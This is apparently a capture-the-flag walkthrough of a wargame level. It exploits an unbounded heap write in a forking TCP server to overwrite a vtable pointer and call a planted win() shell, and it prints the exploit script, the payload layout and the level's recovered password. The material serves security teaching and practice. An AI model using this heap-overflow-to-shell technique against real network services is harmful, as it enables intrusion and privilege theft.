# OverRide - level07 (fsop) Walkthrough

> 64-bit **heap overflow → fake vtable**. A forking TCP server whose heap objects dispatch through
> a vtable pointer; overflow one object into the next object's `vt` and aim it at a fake vtable
> whose `flush` is the planted `win()`.
> **Result (level08 password): `qmumcu881eow3vb0vq7sbxreq0osbpu6`**

level07 changes the shape of the game: there is **no setuid file in the home directory**. Instead a
long-running network service holds the privilege.

---

## 0. Goal — where the privilege lives

```bash
$ ps -eo pid,user,cmd | grep fsop
  795 flag07   /opt/override/fsop        # runs as flag07, listening on 0.0.0.0:4244
```

`fsop` is a **forking server**: every connection is `fork()`ed, and the child does

```c
dup2(cli, 0); dup2(cli, 1); session(cli);
```

So when we get `win()` to run `system("/bin/sh")`, the shell's stdin/stdout **are our socket**. We
simply type `cat /home/flag07/.pass` down the connection:

```
$ cat /home/flag07/.pass
qmumcu881eow3vb0vq7sbxreq0osbpu6
```

Two consequences:
- The exploit is a **network client** (`remote(host, 4244)`), not a local `process`.
- Because the server forks from one parent, its ASLR base is fixed for the whole process lifetime
  — the printed `loader @` (win) address is stable across connections. (We read it per-session
  anyway.)

---

## 1. Recon

### 1-1. The objects (`fsop.c`)

```c
struct vtable { void (*flush)(struct stream *);
                void (*close)(struct stream *); };
struct stream { struct vtable *vt;     // offset 0
                char data[64]; };       // offset 8   -> sizeof 72 -> 0x50 chunk

flush path:  streams[i]->vt->flush(streams[i]);     // double indirection
```

The program prints both `win()` and each stream's heap address, so there is no leaking to do.

### 1-2. The bug

```c
case 2:  // write
    long n = rd_long(fd);               // ★ unbounded, no clamp
    read(fd, streams[i]->data, n);       // linear heap overflow from data (offset 8)
```

`data` is *after* our own `vt`, so a forward overflow reaches the **next** stream's `vt`, not our
own — exactly like level04, but the hijacked pointer is a *vtable* pointer (one extra indirection).

---

## 2. Strategy: point a vtable pointer at memory we control

`flush(B)` dereferences `B.vt` to get a `vtable`, then calls its first member (`flush`). So if we
make `B.vt` point at **our own data**, and put `win` as the first 8 bytes there, the call becomes
`win(B)`.

We control `A.data` fully and know its address. So:

```
*(A.data)        = win                 # A.data doubles as a fake vtable {flush=win, ...}
B.vt             = &A.data             # overflow A.data into B.vt
flush(B) -> B.vt->flush(B) == *(A.data)(B) == win(B) -> system("/bin/sh")
```

### Layout / distances (two adjacent 0x50 chunks)

```
A.data  @ A + 0x08
B.vt    @ A + 0x50            # next 0x50 chunk, vt at its offset 0
distance = 0x50 - 0x08 = 0x48 (72)
```

Overflow payload written into `A.data`:

```
[ p64(win) ][ 'A' * (0x48 - 8) ][ p64(&A.data) ]
   fake vt       filler to B.vt      new B.vt
   (8 bytes)      (64 bytes)          (8 bytes)      total = 0x50 (80) bytes
```

The filler scribbles over B's chunk header, which is harmless (we never free B).

---

## 3. The exploit

```python
io = remote(host, 4244)
win    = leak("loader @ ")
a_addr = create(0)              # stream A heap address (printed)
create(1)                       # stream B  (== A + 0x50)

write(0, p64(win) + b'A'*(0x48-8) + p64(a_addr + 8))   # B.vt -> &A.data; *A.data = win
flush(1)                        # win() -> /bin/sh over the socket
# -> cat /home/flag07/.pass
```

---

## 4. Scripting gotcha (same family as before)

After sending the slot for `flush`, `rd_long()`'s `read(fd, buf, 31)` can swallow `"1\n"` plus the
start of the shell command. A short `sleep` after `flush` before feeding the shell avoids it.

---

## 5. Result

```
$ python3 exploit.py
[+] win()     = 0x619c56c553bb
[+] stream A  = 0x619c787982a0
uid=1019(flag07) gid=1021(flag07) groups=1021(flag07),1002(flaggroup)
FLAG07:
qmumcu881eow3vb0vq7sbxreq0osbpu6
```

**level08 password: `qmumcu881eow3vb0vq7sbxreq0osbpu6`**  (verified: logs in as `level08`).

---

## 6. One-line summary (for review)

```
forking server (child's stdio = our socket) + heap overflow (write 'n' unbounded)
  └─ *(A.data) = win                       (A.data used as a fake vtable)
      └─ overflow A.data -> B.vt = &A.data  (0x48 to reach the next chunk's vt)
          └─ flush(B) -> B.vt->flush(B) == win(B) -> system("/bin/sh")
              └─ child dup2'd the socket => shell talks to us => read /home/flag07/.pass
```

**Takeaways**
- When the vulnerable program is a forking network service, `win()`'s shell speaks over the
  connection — the exploit is a socket client, and the privilege comes from the service's own user.
- A **vtable pointer** is just a function pointer with one extra dereference: point it at memory you
  control (your own buffer) whose first slot is `win`.
- Forking servers keep a single ASLR base, so a printed address is stable — handy, though here it's
  handed to us every session anyway.
